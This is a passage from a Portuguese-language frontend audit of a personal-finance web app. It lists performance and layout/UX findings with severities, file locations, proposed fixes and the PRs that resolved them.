- **Problema:** o `Form.Item` com mais de um filho pode não estar controlando o campo.
- **Correção:** `message`→`title`, só `orientation`; corrigir o `Form.Item`.
- **Evidência:** `_report-b-desktop.json`, `_report-b-mobile.json`.

### 3.6 Performance

#### PERF-01 — Chamada à IA de categorização a cada abertura/edição de descrição, mesmo sem uso
**Severidade:** MÉDIO · **Status:** Corrigido no PR #516 · **Origem:** financeiro
- **Onde:** `FAF/GeneralInfoSection.tsx:81-107`, exibição em `:242`.
- **Problema:** o efeito dispara `agenteApi.categorizar` 800 ms após qualquer mudança de `descricao` com ≥4 caracteres, inclusive no `reset` ao abrir lançamento existente; a sugestão só aparece sem categoria; não há cancelamento.
- **Impacto:** cada abertura de lançamento editável = 1 chamada de LLM descartada; resposta de texto antigo pode aparecer depois.
- **Correção:** sair cedo com categoria preenchida ou campo não-dirty; contador/`AbortController`.

#### PERF-02 — Filtros de texto disparam uma requisição por tecla
**Severidade:** MÉDIO · **Status:** Corrigido no PR #516 (`useDebouncedFilters` nas listas de contas, movimentações, faturas, recorrências e cadastros) · **Origem:** financeiro, features-b
- **Onde:** `fin/FinancialAccountListPage.tsx:202-209, 813-847`; `fin/MovimentacoesPage.tsx:148-155, 498-503`; `fin/FaturasPage.tsx:139, 323-328`; `fin/RecurrenceListPage.tsx:44, 165-170`; `features/cadastros/MasterDataListPage.tsx:157, 163-168, 206-213` (teste `MasterDataListPage.test.tsx:91-95` consolida o comportamento).
- **Problema:** `useDeferredValue` adia render, não rede; cada caractere vira `queryKey` nova e escrita no `sessionStorage`; colunas/arrays de export recriados a cada render.
- **Impacto:** buscar "cliente" = 7 requisições; em 4G a tabela pisca "Carregando" a cada uma.
- **Correção:** `useDebouncedValue(filters, 300)` para a query (já existe `useReportSearch` em relatórios; mover para `hooks/`).

#### PERF-03 — Formulário de Conta gerencial busca 500 contas a cada tecla
**Severidade:** MÉDIO · **Status:** Corrigido no PR #516 · **Origem:** features-b
- **Onde:** `features/cadastros/MasterDataFormPage.tsx:298, 311-314, 330-342`; `features/cadastros/module-config.tsx:214-218, 806`.
- **Problema:** `dynamicOptionsDepsJson = JSON.stringify(watchedValues)` muda a cada caractere e dispara `loadOptionsWith` (`pageSize: 500`), sem cancelamento.
- **Impacto:** "Alimentação" = 11 requisições de 500 linhas; respostas fora de ordem podem deixar "Conta de reembolso" com o tipo errado.
- **Correção:** dependências por campo (`dependsOn: ['tipo']`); ignorar resposta obsoleta.

#### PERF-04 — Dashboard: 12 requisições na abertura, 8 a cada troca de mês
**Severidade:** MÉDIO · **Status:** Corrigido no PR #516 (uma consulta de faturas por competência para os dois widgets; análise de IA automática só no mês atual, sob demanda nos outros; endpoint agregado fica como evolução do backend) · **Origem:** features-b
- **Onde:** `features/dashboard/pages/DashboardPage.tsx:43-84`; `features/dashboard/components/DashboardFaturasCartao.tsx:13-26`, `DashboardCartoesBreakdown.tsx:14-24`, `DashboardPlanos.tsx:27-31`, `DashboardInvestimentos.tsx:17-21`, `DashboardAiInsights.tsx:41-46`.
- **Problema:** faturas abertas é subconjunto de faturas do mês (duas chamadas); insights de IA refeitos a cada mês navegado.
- **Impacto:** abertura lenta em rede móvel e custo de IA por navegação (cache no backend não verificado).
- **Correção:** uma consulta de faturas por competência compartilhada; insights sob demanda ou só para o mês atual; a médio prazo, endpoint agregado.

#### PERF-05 — Revisão de importação WhatsApp: `JSON.parse` repetido e re-render da tabela inteira a cada tecla
**Severidade:** MÉDIO · **Status:** Corrigido no PR #516 (payload parseado uma vez por texto; campos de texto do rascunho com estado local, gravados ao sair do campo) · **Origem:** features-c
- **Onde:** `features/importacoes-whatsapp/ImportacaoWhatsappDetailPage.tsx:79-86` e chamadas em `:236, 346, 369, 801-806, 829, 958, 987`.
- **Problema:** `parsePayload` roda 5–6 vezes por linha por render; cada tecla re-renderiza até 100 linhas.
- **Impacto:** digitação com atraso em faturas grandes, sobretudo no celular.
- **Correção:** `useMemo` de `Map<itemId, payload>`; linha em componente memoizado com rascunho local.

#### PERF-06 — Conciliação de fatura: "Salvar rascunho" faz um PUT sequencial por item pendente
**Severidade:** MÉDIO · **Status:** Corrigido no PR #516 · **Origem:** features-c
- **Onde:** `features/conciliacao/ConciliacaoFaturaPage.tsx:83-97`.
- **Problema:** percorre todos os pendentes com `await` em série, alterados ou não.
- **Impacto:** 80 pendentes → 80 requisições em fila para salvar uma alteração.
- **Correção:** rastrear ids sujos e salvar só esses, em lotes de 5 (como `confirmar()`), ou endpoint de lote.

#### PERF-07 — PWA: precache de 2,7 MB, fontes duplicadas e bloqueantes, ícones que quebram offline
**Severidade:** MÉDIO · **Status:** Corrigido no PR #516 e no PR #520 (Inter, Plus Jakarta Sans e subset de 168 ícones do Material Symbols auto-hospedados em `public/fonts`, com `preload`; Google Fonts fora do HTML, CSP e runtime cache; `scripts/build-icon-font.mjs` regera o subset e um teste acusa ícone fora dele) · **Origem:** core, ui-base, telas
- **Onde:** `/vite.config.ts:23` (`globPatterns` precacheia 140 arquivos, 2.734 KiB, incluindo `RelatoriosPage` 416 kB e `AgenteChatPage` 167 kB), `:27-34` (CacheFirst para Google Fonts); `/index.html:20-21`; `styles/theme.css:1` (`@import` de fontes duplicando o `<link>`; bloqueia render); Material Symbols com eixos completos, sem `preconnect`; ícones como texto sem `aria-hidden` (ex.: `layouts/NeonLedgerLayout.tsx:199,207,261,503`; `components/layout/FilterCard.tsx:24,33,49,59`; `components/data/AppDataTable.tsx:435`); dois sistemas de ícone (Material Symbols + `@ant-design/icons` em 24 arquivos).
- **Problema:** o CSS do Google Fonts é pedido sem `crossorigin` (resposta opaca) e o `CacheFirst` só guarda status 200 — a folha de fontes nunca entra no cache.
- **Impacto:** primeiro acesso em rede móvel paga 2,7 MB; offline ou com a fonte fora, a UI mostra "menu", "logout", "account_balance" como texto e leitores de tela leem essas palavras.
- **Correção:** self-host das fontes (`@fontsource` ou woff2 em `public/`) com subset de ícones (ou ~40 ícones SVG num `<Icon name>` com `aria-hidden`); remover o `@import`; `globIgnores` para chunks pesados de rota com `StaleWhileRevalidate`.
- **Medição de bundle (build local):** `index` 435 kB (131 gzip), `RelatoriosPage` 416 kB (118 gzip, recharts), `ColorPresets` (antd) 185 kB, `AgenteChatPage` 167 kB, CSS 144 kB.

#### PERF-08 — `conciliacoesApi.listar`: paginação no cliente + N+1 + falha total por uma conta
**Severidade:** MÉDIO · **Status:** Corrigido no PR #522 (`GET /conciliacoes/paginado` com `page`/`pageSize`/`busca`; o nome da conta vem em `contaBancariaNome`, sem GET por conta; busca por nome do arquivo no servidor). Antes: PR #516 com `Promise.allSettled` · **Origem:** core
- **Onde:** `services/http/conciliacoes-api.ts:33-42`, `:19-20`.
- **Problema:** baixa todas as conciliações, pagina/filtra no cliente e faz um GET por conta bancária; `nomes.get(...)!` e `Promise.all` sem tratamento.
- **Impacto:** uma conta bancária com 404 derruba a listagem inteira; tudo é rebaixado a cada troca de página.
- **Correção:** backend devolver `contaBancariaNome` e paginar no servidor; enquanto isso, `Promise.allSettled` com fallback "Conta removida".

#### PERF-09 — Recomputações por render em Relatórios
**Severidade:** BAIXO · **Status:** Corrigido no PR #516 · **Origem:** features-b
- **Onde:** `features/relatorios/RelatoriosPage.tsx:133` (`buildInadimplenciaRows` fora de `useMemo`, invalidando o memo de `:238-248`), `:1069-1072` (`buildAlertas` duas vezes), `:46-98` (22 `useReportUrlState`; cada tecla faz `history.replaceState`, e o Safari/iOS limita a 100 chamadas em 30 s).
- **Correção:** `useMemo`; texto de busca em estado local e URL só com debounce.

### 3.7 Layout e UX — Web

#### UX-W-01 — Formulário de conta no desktop: selects truncados a 4 caracteres e datas cortadas
**Severidade:** ALTO · **Status:** Corrigido no PR #521 (formulário de conta e grade do lançamento rápido sem campos truncados; seção de pagamento por container query: 2 colunas só quando cabem) · **Origem:** telas
- **Onde:** `FAF/GeneralInfoSection.tsx:179` (`md:grid-cols-3` em card de ~660 px, cada select com botão "+"); `FAF/TermsValueSection.tsx` (4 colunas); `components/quick-launch/QuickLaunchButton.tsx` (mesma grade no modal).
- **Problema:** em 1440 px sobra largura, mas Recebedor/Categoria/Membro ficam em três colunas estreitas.
- **Impacto:** o valor já selecionado fica ilegível ("Supe" para "Supermercado Pão de Açúcar", "2.12."); não dá para conferir recebedor/categoria sem abrir o select.
- **Correção:** 2 colunas (Recebedor | Categoria) e Membro em linha própria, ou largura mínima de 220 px por campo; datas com `min-width: 150px`. No mobile já está legível.
- **Evidência:** `a-contas-pagar-novo-desktop-full.png`, `a-contas-pagar-detalhe-desktop.png`, `x-modal-quicklaunch-desktop.png`.

#### UX-W-02 — Tabela de Faturas: "Fechamento dd/mm/aaaa" invade a coluna Vencimento
**Severidade:** ALTO · **Status:** Corrigido no PR #500 · **Origem:** telas
- **Onde:** `fin/FaturasPage.tsx:442`; layout fixo em `components/data/AppDataTable.tsx:614`.
- **Problema:** a primeira coluna é estreita demais; o texto vaza sobre a data de vencimento (duas datas misturadas), mesmo com a sidebar recolhida.
- **Correção:** largura mínima ~190 px para Mês/Ano ou fechamento em coluna própria; `overflow:hidden; text-overflow:ellipsis` nas células.
- **Evidência:** `a-faturas-desktop.png`, `x-sidebar-colapsada-desktop.png`.

#### UX-W-03 — Sem tema claro e tokens duplicados/hardcoded: o design system não é a fonte da verdade
**Severidade:** ALTO · **Status:** Corrigido no PR #520 (um único `@theme` com tokens semânticos, `--color-info` próprio, `--text-eyebrow`/`--radius-*`/`--spacing-control*`; tema claro em `:root[data-theme="light"]` com alternância Claro/Escuro/Sistema; antd acompanha via `buildAntdTheme`; `color-scheme` e duas `theme-color`; paletas `amber/red/emerald/sky` e `text-white` trocadas por tokens) · **Origem:** ui-base (telas confirma a ausência de tema claro)
- **Onde:** tokens definidos duas vezes em `styles/theme.css:5-64` (`@theme`) e `:66-100` (`:root`); `--color-info` = `--color-success` = primary (`:58-60, 98-100`); `color-scheme` não declarado; `app/AppProviders.tsx:11` fixa `theme.darkAlgorithm`; hardcodes em `layouts/NeonLedgerLayout.tsx:49-50, 281-286, 402, 425, 512`, `components/data/AppDataTable.tsx:361,373`, `components/ui/Tooltip.tsx:74-75`, `NeonBadge.tsx:37`, `styles/theme.css:144-158, 2599-2625`; `text-white` em 35 pontos; `amber-400`/`red-400` em vez de `warning`/`error` (`components/data/StatusBadge.tsx:7`, `SummaryCard.tsx:8`, `components/quick-launch/QuickLaunchButton.tsx:1008,1265`); `/index.html:10` e `manifest.json` usam `#0a0e12` enquanto a superfície é `#0d0f11`.
- **Problema:** trocar a cor primária ou criar tema claro exige caçar literais; tipografia e espaçamento sem tokens (168 ocorrências de `text-[9px|10px|11px]`, alturas `h-9/h-10/h-11/min-h-[54px]`, raios `lg/xl/2xl/3xl`).
- **Impacto:** uso em ambiente claro sem alternativa; inconsistência crescente; manutenção cara.
- **Correção:** (1) manter só o `@theme`; (2) tokens semânticos que faltam (`--color-info` próprio, `--text-eyebrow`, `--radius-control`, `--radius-card`, `--control-h-*`); (3) `text-primary/text-error` e `text-on-surface` no lugar dos literais; (4) tema claro via `:root[data-theme="light"]` + `prefers-color-scheme`, `color-scheme: dark light`, alternando o algoritmo do antd; (5) duas `<meta name="theme-color">` com `media`. Fazível em fatias (1–3 primeiro).

#### UX-W-04 — CSS fora de layer anula utilities do Tailwind: `.safe-px`/`.safe-pb`, `h1..h6` e `table-layout.css`
**Severidade:** MÉDIO · **Status:** Corrigido no PR #507 (a/b) e no PR #520 (c/d: `h1..h6` em `@layer base`, `table-layout.css` em `@layer components` sem reescrever `.text-*`; antd em `@layer antd` via `StyleProvider`) · **Origem:** ui-base (MÉDIO), telas (BAIXO)
- **Onde:** `styles/theme.css:121-129, 179-182`; `layouts/NeonLedgerLayout.tsx:370-371` (`px-4 md:px-8 … safe-px`), `:512` (`pb-5 … safe-pb safe-px`), `:379`, `:314`, `:453`; `components/data/table-layout.css:5-7,13`.
- **Problema:** no Tailwind v4 as utilities ficam em `@layer utilities`; regras fora de layer vencem. (a) `.safe-px` mata o `md:px-8` do `<main>` (desktop com 16 px de gutter em vez de 32); (b) `.safe-pb` mata o `pb-5` da bottom nav (sem inset o padding vira 0); (c) `h1..h6{font-weight:600}` anula `font-black/bold` em 64 títulos (e a fonte carregada vai só até 800); (d) `table-layout.css` reescreve `.text-xs`, `.text-sm`, `.text-[10px]` dentro de `.listing-table` (o JSX diz 10 px e renderiza 12 px).
- **Impacto:** layout diferente do que o código declara; ajustes "não funcionam" e geram `!` em cascata.
- **Correção:** CSS próprio em layers (`@layer base`, `@layer components`), reset do antd importado em layer; `.safe-*` como utilities compostas (`pb-[calc(1.25rem+env(safe-area-inset-bottom))]`, `padding-inline: max(var(--page-px), env(...))`); tamanhos da tabela no próprio componente. Mudança visual global — conferir com capturas.
- **Evidência:** `a-contas-pagar-desktop.png` (conteúdo a 16 px da sidebar); rótulos da bottom nav a ~10 px da borda em todas as capturas mobile.

#### UX-W-05 — Erro de carregamento aparece como "vazio" ou como zeros
**Severidade:** MÉDIO · **Status:** Corrigido no PR #520 (`InlineError` com "Tentar novamente" nos cards de faturas, cartões, planos e investimentos; KPIs do dashboard, Relatórios e Agenda mostram "—" em falha; mensagem única em português; `buildAlertas` não afirma "Nenhuma conta vencida" sem resumo) · **Origem:** features-b, telas, features-c (parte do achado de Agenda)
- **Onde:** `features/dashboard/components/DashboardFaturasCartao.tsx:13, 43-46`, `DashboardCartoesBreakdown.tsx:14, 67-70`, `DashboardPlanos.tsx:27, 77-83`, `DashboardInvestimentos.tsx:17, 83-89`; `features/dashboard/pages/DashboardPage.tsx:56-60, 73-84, 88`; `features/relatorios/RelatoriosPage.tsx:278-280, 373, 414-416, 475-480, 1069-1071`; `features/relatorios/relatorios-helpers.ts:35-43`; `features/agenda/AgendaPage.tsx:125-137, 310-317`.
- **Problema:** cards só leem `data`/`isPending`; em falha mostram "Nenhuma fatura em aberto. 🎉", "Nenhum plano ativo"; falha de orçamento/fluxo vira R$ 0,00; em Relatórios o estado vazio aparece enquanto a fonte carrega e `buildAlertas` afirma "Nenhuma conta vencida" com `resumo` indefinido; a Agenda mostra "Não há contas a pagar ou receber". Com a API fora, aparecem um toast "Falha na comunicacao com a API" + banner "Network Error", KPIs "R$0,00" em verde e "Carregando faturas..." preso; o toast cobre "Lançar" e o nome do usuário.
- **Impacto:** em app financeiro, "Saldo atual R$0,00" durante falha de rede é informação falsa; no PWA offline é o estado padrão (não há cache de API).
- **Correção:** tratar `isError` com mensagem + "Tentar novamente" (padrão de `DashboardAnomalies`/`DashboardCashHealth`); KPIs em skeleton/"—" em erro; não renderizar o corpo da aba enquanto `!ready`; um único banner em português; faixa "Sem conexão" com `navigator.onLine === false`.
- **Evidência:** `error-api-offline-dashboard-desktop.png`, `error-api-offline-contas-pagar-desktop.png`.

#### UX-W-06 — Troca de mês no dashboard mantém números do mês anterior sem indicação
**Severidade:** MÉDIO · **Status:** Corrigido no PR #520 ("Atualizando para <mês>…" e KPIs com opacidade/`aria-busy` enquanto `isPlaceholderData`) · **Origem:** features-b
- **Onde:** `features/dashboard/pages/DashboardPage.tsx:49-54, 79-84, 120-122`.
- **Problema:** `placeholderData: (prev) => prev` em resumo e contas gerenciais; `loadingSummary` só no primeiro carregamento.
- **Impacto:** KPIs de junho sob o seletor "julho" até a resposta chegar.
- **Correção:** indicador "Atualizando…"/opacidade quando `isPlaceholderData`.

#### UX-W-07 — Lista de contas: sem acesso ao detalhe de lançamentos liquidados/parciais
**Severidade:** MÉDIO · **Status:** Corrigido no PR #520 (botão de detalhe sempre visível — "Ver detalhes" em liquidadas — e linha clicável) · **Origem:** financeiro
- **Onde:** `fin/FinancialAccountListPage.tsx:485-497, 854-878` (sem `onRowClick`); `FAF/SummarySidebar.tsx:636-637`.
- **Problema:** para LIQUIDADA/PARCIAL o botão "Detalhes/Editar" é trocado por "Estornar", mas o form oferece "Gerar Reembolso", histórico e conta vinculada para LIQUIDADA.
- **Impacto:** sem caminho pela lista para ver histórico ou gerar reembolso de conta paga.
- **Correção:** manter sempre o botão de detalhe e acrescentar o de estorno, ou `onRowClick`.

#### UX-W-08 — Ações financeiras de um clique, sem confirmação, e cache não invalidado
**Severidade:** MÉDIO · **Status:** Corrigido no PR #520 (`ConfirmDialog` em estornar pagamento de fatura e encerrar recorrência; mutations da fatura invalidam faturas/itens, contas a pagar, extrato e dashboard; conta bancária só é pré-selecionada quando há uma) · **Origem:** financeiro
- **Onde:** `fin/FaturaDetailPage.tsx:286, 299, 408, 433` (fechar, reabrir, pagar e estornar pagamento de fatura), `:93-97`; `fin/RecurrenceDetailPage.tsx:98-110, 199-203` (encerrar recorrência é irreversível); `fin/FinancialAccountListPage.tsx:241, 889` (liquidação já vem com a primeira conta bancária selecionada).
- **Problema:** além da falta de confirmação, as mutations da fatura só atualizam o cache do detalhe e não invalidam `['faturas','list']`, `['faturas','itens']`, contas a pagar nem extrato.
- **Impacto:** ações irreversíveis por engano; telas até 30 s com dado antigo.
- **Correção:** `ConfirmDialog` em estornar/encerrar; não pré-selecionar conta bancária quando houver mais de uma; `invalidateQueries` nos `onSuccess`. (Ver também BUG-06, BUG-27 e BUG-32.)

#### UX-W-09 — Botão salvar desabilitado sem dizer o motivo (cadastros)
**Severidade:** MÉDIO · **Status:** Corrigido no PR #520 (botão sempre habilitado, `mode: onTouched`; o envio mostra os erros) · **Origem:** features-b
- **Onde:** `features/cadastros/MasterDataFormPage.tsx:295, 451, 635`.
- **Problema:** `mode: 'onChange'` + `submitDisabled={!isValid}`: campos nunca tocados não exibem erro.
- **Impacto:** nova conta bancária com "Data do saldo inicial" vazia → botão cinza sem mensagem.
- **Correção:** manter o botão habilitado e deixar o `handleSubmit` mostrar os erros. (Rótulos sem associação do mesmo achado: A11Y-02.)

#### UX-W-10 — Gráficos: impressão, leitura e acessibilidade
**Severidade:** MÉDIO · **Status:** Corrigido no PR #520 (cores por variáveis CSS com `@media print` para eixos/grade/texto do SVG; gráfico duplicado do Comparativo removido; DRE com receitas verdes e despesas vermelhas; eixo com `Intl` compacto; Cash Pulse com escala real, linha do zero, barras como `button` com `aria-label` e setas, rodapé com as datas reais) · **Origem:** features-b
- **Onde:** `features/relatorios/RelatoriosPage.tsx:929-943, 971-990, 1132-1146`; `styles/theme.css:2978-3027`; `features/dashboard/components/DashboardCashPulse.tsx:81-108, 130-133`; `features/relatorios/relatorios-helpers.ts:154-156`.
- **Problema:** (a) PDF = `window.print()` com eixos `rgba(255,255,255,0.5)` e grade branca, invisíveis no papel; a regra de impressão não cobre SVG; (b) Comparativo com dois gráficos dos mesmos dados e três vermelhos para Despesas (`#f0857f`, `#ef4444`, `text-error`); em Análises, Receitas e Despesas ambas verdes (`:1144`); (c) eixo `R$${(v/1000).toFixed(0)}k` mostra "R$0k/R$1k" abaixo de mil; (d) Cash Pulse: barras são `div` sem foco/teclado/`aria`, saldo negativo sobe como barra positiva, a barra de hoje tem altura fixa de 95%, rodapé "Projeção 30D" fixo.
- **Impacto:** relatório impresso sem escala; o dia atual sempre parece o maior saldo do mês.
- **Correção:** cores por CSS variables com override em `@media print`; remover o gráfico duplicado; `Intl.NumberFormat` com `notation: 'compact'`; Cash Pulse com altura real, linha zero e barras como `button` com `aria-label`.

#### UX-W-11 — `AppDataTable`: loading troca a tabela por spinner; coluna fixa transparente; sem ordenação no mobile
**Severidade:** MÉDIO · **Status:** Corrigido no PR #520 (skeleton só na primeira carga e opacidade + `aria-busy` nas seguintes; fundo na célula sticky; "Ordenar por" no celular; linha única de renderização; linhas e cards clicáveis por teclado; `emptyAction`/`emptyIcon`/`emptyDescription`) · **Origem:** ui-base
- **Onde:** `components/data/AppDataTable.tsx:414-416` (retorna `PageState` de 360 px e remove a paginação), `:670, :690` (`sticky right-0 … bg-transparent`), `:478-615` (compacto sem controle de ordenação; `aria-label` em `<div>` sem role em `:478`), `:487-510` (no fallback sem `mobileRole` o `onRowClick` não é ligado), `:660/:680` (linha clicável sem `tabIndex`/teclado), `:655-697` (markup de linha duplicado), `:431-439` (vazio sempre com ícone "database", sem ação).
- **Problema/impacto:** trocar de página ou ordenar faz a lista sumir e a altura saltar; com rolagem horizontal o conteúdo passa por baixo da coluna "Ações"; no celular não há como reordenar.
- **Correção:** manter dados anteriores com overlay + `aria-busy` (`placeholderData: keepPreviousData`), skeleton só na primeira carga; fundo na célula sticky; "Ordenar por" acima dos cards; unificar `renderRow`; aceitar `emptyAction`/`emptyIcon`.

#### UX-W-12 — `ComboBox`: não dá para limpar a seleção; popup não acompanha scroll; busca sensível a acento; ARIA incompleta
**Severidade:** MÉDIO · **Status:** Corrigido no PR #521 (`clearable` com ×, busca sem acento, `role=listbox/option` + `aria-controls`/`aria-activedescendant`, posição acompanha rolagem via `usePopoverPosition`, lista em sheet no celular; cartão e conta bancária do pagamento limpáveis) · **Origem:** ui-base
- **Onde:** `components/forms/ComboBox.tsx:65-91, 201-211, 344-348` (apagar o texto não chama `onChange('')`), `:178-193` (posição `fixed` calculada uma vez; idem `components/forms/DateInput.tsx:154-174`), `:136-141` (filtro sem normalizar acentos), `:330-333` (`role="combobox"` sem `aria-controls`/`aria-activedescendant`; lista sem `role="listbox"`/`option`), `:198` + `:343` (`onBlur` duas vezes no Tab).
- **Impacto:** campo opcional (cartão, conta bancária em `FAF/PaymentSection.tsx`) não volta a "nenhum"; ao rolar o modal a lista fica descolada do campo; "credito" não encontra "Crédito"; no celular a lista pode ficar coberta pelo teclado (não verificado em dispositivo).
- **Correção:** prop `clearable` com botão ×; reposicionar em `scroll`/`resize`/`visualViewport.resize` (ou fechar ao rolar); `normalize('NFD')`; completar ARIA; extrair `usePopoverPosition` compartilhado com `DateInput`.

#### UX-W-13 — Header: altura fixa presumida, estouro em telas estreitas e seletor de espaço mal posicionado
**Severidade:** MÉDIO · **Status:** Corrigido no PR #520 (`--header-h`/`--shell-header-h` usados por header, sidebar, main e drawer; logo oculto abaixo de `sm` com título da página no lugar; nome e espaço no menu do avatar; aviso da troca de espaço exibido após o reload via `sessionStorage`) · **Origem:** ui-base
- **Onde:** `layouts/NeonLedgerLayout.tsx:190-266`, `:295` (`top-[72px]`), `:371` (`pt-24`), `:201` (logo `text-2xl whitespace-nowrap`), `:223-237` (nome + `Select` com `marginTop:6`), `:214-238` (seletor `hidden lg:flex`), `:171-172` (`notify` seguido de `window.location.reload()`); `styles/theme.css:107-109`.
- **Problema:** a sidebar assume header de 72 px, mas nome + select passam disso e o header cobre o topo da sidebar (estimativa por classes; não medido); em 360 px os itens somam ≈410 px e `html{overflow-x:hidden}` esconde o estouro; o toast "Espaço ativo atualizado" é destruído pelo reload; no mobile não há seletor de espaço no shell.
- **Correção:** `--header-h` usado por header/sidebar/main/drawer; logo reduzido abaixo de `sm`; nome + seletor num menu do avatar (desktop) e no topo do drawer (mobile); toast após o reload (flag em `sessionStorage`) ou invalidação de queries em vez de reload.

#### UX-W-14 — Listagens desktop: tabela começa abaixo da dobra; células quebram em 4–6 linhas
**Severidade:** MÉDIO · **Status:** Corrigido no PR #520 (KPIs em faixa de 3 itens, contagem como legenda; busca sempre visível e demais filtros em "Mais filtros" com chips removíveis; descrição com `line-clamp-2` + `title`; tabela em 14 px) · **Origem:** telas
- **Onde:** `fin/MovimentacoesWorkspacePage.tsx`, `components/layout/ListPageShell.tsx`, `components/data/ListSummaryCards.tsx`, `components/data/table-layout.css`.
- **Problema:** 5 KPIs (dois iguais: "Total pendente" e "Valor total filtrado"; "Registros filtrados" repete o rodapé) + card de filtros de 3 linhas sempre aberto ocupam ~560 px; Descrição/Recebedor/Pagador com ~140 px e fonte de 17 px, enquanto Parcela e Forma sobram.
- **Impacto:** primeira linha em y≈750 de 900; descrição em 6 linhas; nome em 2 linhas em toda linha.
- **Correção:** faixa compacta de KPIs (~64 px, 3 itens); filtros recolhidos em uma linha (busca + status + "Mais filtros"); fonte 14 px; `line-clamp-2` + tooltip; colunas flexíveis. No mobile, só a redução de KPIs.
- **Evidência:** `a-contas-pagar-desktop.png`, `a-contas-pagar-desktop-full.png`, `a-contas-pagar-mobile.png`.

#### UX-W-15 — Quem rola é o `body`, não o documento
**Severidade:** MÉDIO · **Status:** Corrigido no PR #520 (`html` sem `overflow`; `body` com `overflow-x: clip`) · **Origem:** telas
- **Onde:** `styles/theme.css:107-117` (`html { overflow-x: hidden }` + `body { overflow-x: hidden }`).
- **Problema:** com `overflow` não-visível nos dois, o `body` vira o contêiner de rolagem; `window.scrollY` fica sempre 0.
- **Impacto:** restauração de scroll do react-router e `window.scrollTo` deixam de funcionar; em navegador mobile a barra de endereço não recolhe e o "tocar no topo" do iOS pode não agir; overflows horizontais ficam escondidos em vez de corrigidos.
- **Correção:** remover do `html` e usar `overflow-x: clip` no `body`; testar drawer e modais.
- **Evidência:** `bodyScrolls: true` em `_report-*.json`.

#### UX-W-16 — Sidebar e drawer totalmente verdes: item ativo pouco distinto, 26 itens em lista plana e ícones faltando
**Severidade:** MÉDIO · **Status:** Corrigido no PR #520 (inativos em `on-surface-variant`, ativo em primary + `font-semibold` + borda; ícones em `navigation.ts`, `navIcons` removido; "Cadastros" recolhido por padrão no drawer, "Conta" no menu do avatar) · **Origem:** telas, ui-base
- **Onde:** `layouts/NeonLedgerLayout.tsx:20-47` (`navIcons` sem `/fechamento`, `/conciliacoes`, `/simulador-compra`; com chaves sem item de menu: `/contas-pagar`, `/contas-receber`, `/faturas/importar`), `:314, :330-357`; `constants/navigation.ts` (`NavItem.icon` existe e não é usado).
- **Problema:** todos os itens e títulos de grupo usam a cor primária; o ativo só muda o fundo (12%); três itens caem no ícone `circle` genérico.
- **Impacto:** verde é também "valor positivo" e botão primário — a tela inteira compete pela atenção.
- **Correção:** inativos em `on-surface-variant`, ativo em primary + `font-semibold`; mover o ícone para `navigation.ts` e apagar `navIcons` (ícones sugeridos: `fact_check`, `compare_arrows`, `calculate`); grupos "Cadastros" e "Conta" recolhidos por padrão no drawer.
- **Evidência:** `a-contas-pagar-desktop.png`, `x-drawer-menu-mobile.png`, `x-sidebar-colapsada-desktop.png`.

#### UX-W-17 — Três famílias visuais convivendo; telas com vocabulário diferente do restante
**Severidade:** MÉDIO · **Status:** Parcial (PR #521: ApiKeys com `DateInput` (min/max), AccessDenied, conciliação bancária com `StatusBadge`/`ConfirmDialog`, revisão do WhatsApp e ImportarFatura com alvos e rótulos do padrão, modais de planos/investimentos no padrão. Ainda em antd puro: formulários de importações, família e vínculo do WhatsApp; trocar exige reescrever esses formulários e fica para uma rodada dedicada) · **Origem:** telas (MÉDIO), features-c (BAIXO), financeiro, features-b
- **Onde:** `features/pendencias/PendingCenterPage.tsx`; `features/seguranca/ApiKeysPage.tsx:203` (`type="date"` nativo); `features/seguranca/ConfiguracaoLlmPage.tsx`; `features/simulador/SimuladorCompraPage.tsx`; `features/cadastros/PessoaResumoFinanceiroPage.tsx:3, 60-67, 108-120` (antd `Card`/`Tag`, `text-green-600`/`text-amber-500`); `routes/NotFoundPage.tsx` (antd `Result` claro em fundo escuro); importações/família/WhatsApp/convite em antd puro (`Card`, `Space`, `Typography`, `Form`); `fin/ImportarFatura*.tsx` com `Modal/Select/Tag/Checkbox/Spin/Upload` do antd; planos/investimentos/segurança/simulador com `<input>`/`<select>` crus (mesma string de classe 12+ vezes em `InvestimentosPage`/`PlanosPage`); `features/conciliacao/NovaConciliacaoModal.tsx:86, 96` (`formFieldClass` em `<div>`); `features/alertas/AlertasConfigPage.tsx:268` (`p-6` próprio); cores fixas `emerald-500`/`amber-500`/`text-white`/`#2bf58e`; `features/dashboard/components/DashboardCashHealth.tsx` (card fora do padrão; `h2` enquanto os outros usam `h3`).
- **Problema:** essas telas não usam `SelectFilter`, `DateInput`, `SummaryCard`, `StatusBadge` nem os tokens; parecem de outro produto (data nativa "mm/dd/yyyy" enquanto o resto usa "dd/mm/aaaa").
- **Correção:** padronizar em `FormPrimitives` + `QuickAddModal` + componentes de `components/{forms,layout,data}`; 404 com ícone Material + "Página não encontrada".
- **Evidência:** `a-pendencias-desktop.png`, `a-pendencias-mobile.png`, `b-api-keys-mobile.png`, `b-pessoa-resumo-mobile.png`, `b-not-found-mobile.png`.

#### UX-W-18 — Estados vazios sem orientação nem ação; dois componentes diferentes
**Severidade:** MÉDIO · **Status:** Corrigido no PR #521 (checklist "Primeiros passos" no dashboard com plano de contas padrão via `seed-plano-inicial`; listas de cadastros e de contas a pagar/receber com frase específica e botão de criação no estado vazio) · **Origem:** telas
- **Onde:** `components/data/AppDataTable.tsx:390` (`'Nenhum registro encontrado.'`); páginas de Planos/Investimentos/Pendências (outro componente).
- **Problema:** um espaço novo não tem contas, pessoas, formas nem plano de contas, e nada diz por onde começar; o dashboard vazio mostra 15 blocos zerados; `POST /contas-gerenciais/seed-plano-inicial` existe sem convite visível nas telas vazias capturadas.
- **Correção:** checklist de primeiros passos no dashboard vazio (conta bancária, plano de contas padrão, forma de pagamento, primeiro lançamento); cada lista vazia com frase específica + botão primário; um componente `EmptyState`.
- **Evidência:** `empty-contas-bancarias-mobile.png`, `empty-pessoas-mobile.png`, `empty-faturas-mobile.png`, `empty-dashboard-mobile-full.png`, `empty-planos-mobile.png`, `empty-pendencias-mobile.png`.

#### UX-W-19 — Formulário de conta: "Passo 4" duplicado e 2.400 px de altura no desktop
**Severidade:** MÉDIO · **Status:** Corrigido no PR #520 ("Passo N" removido; "Rateio" e "Detalhes" recolhíveis — abertos quando têm conteúdo ou erro; resumo `sticky` abaixo do header) · **Origem:** telas (MÉDIO), financeiro (BAIXO)
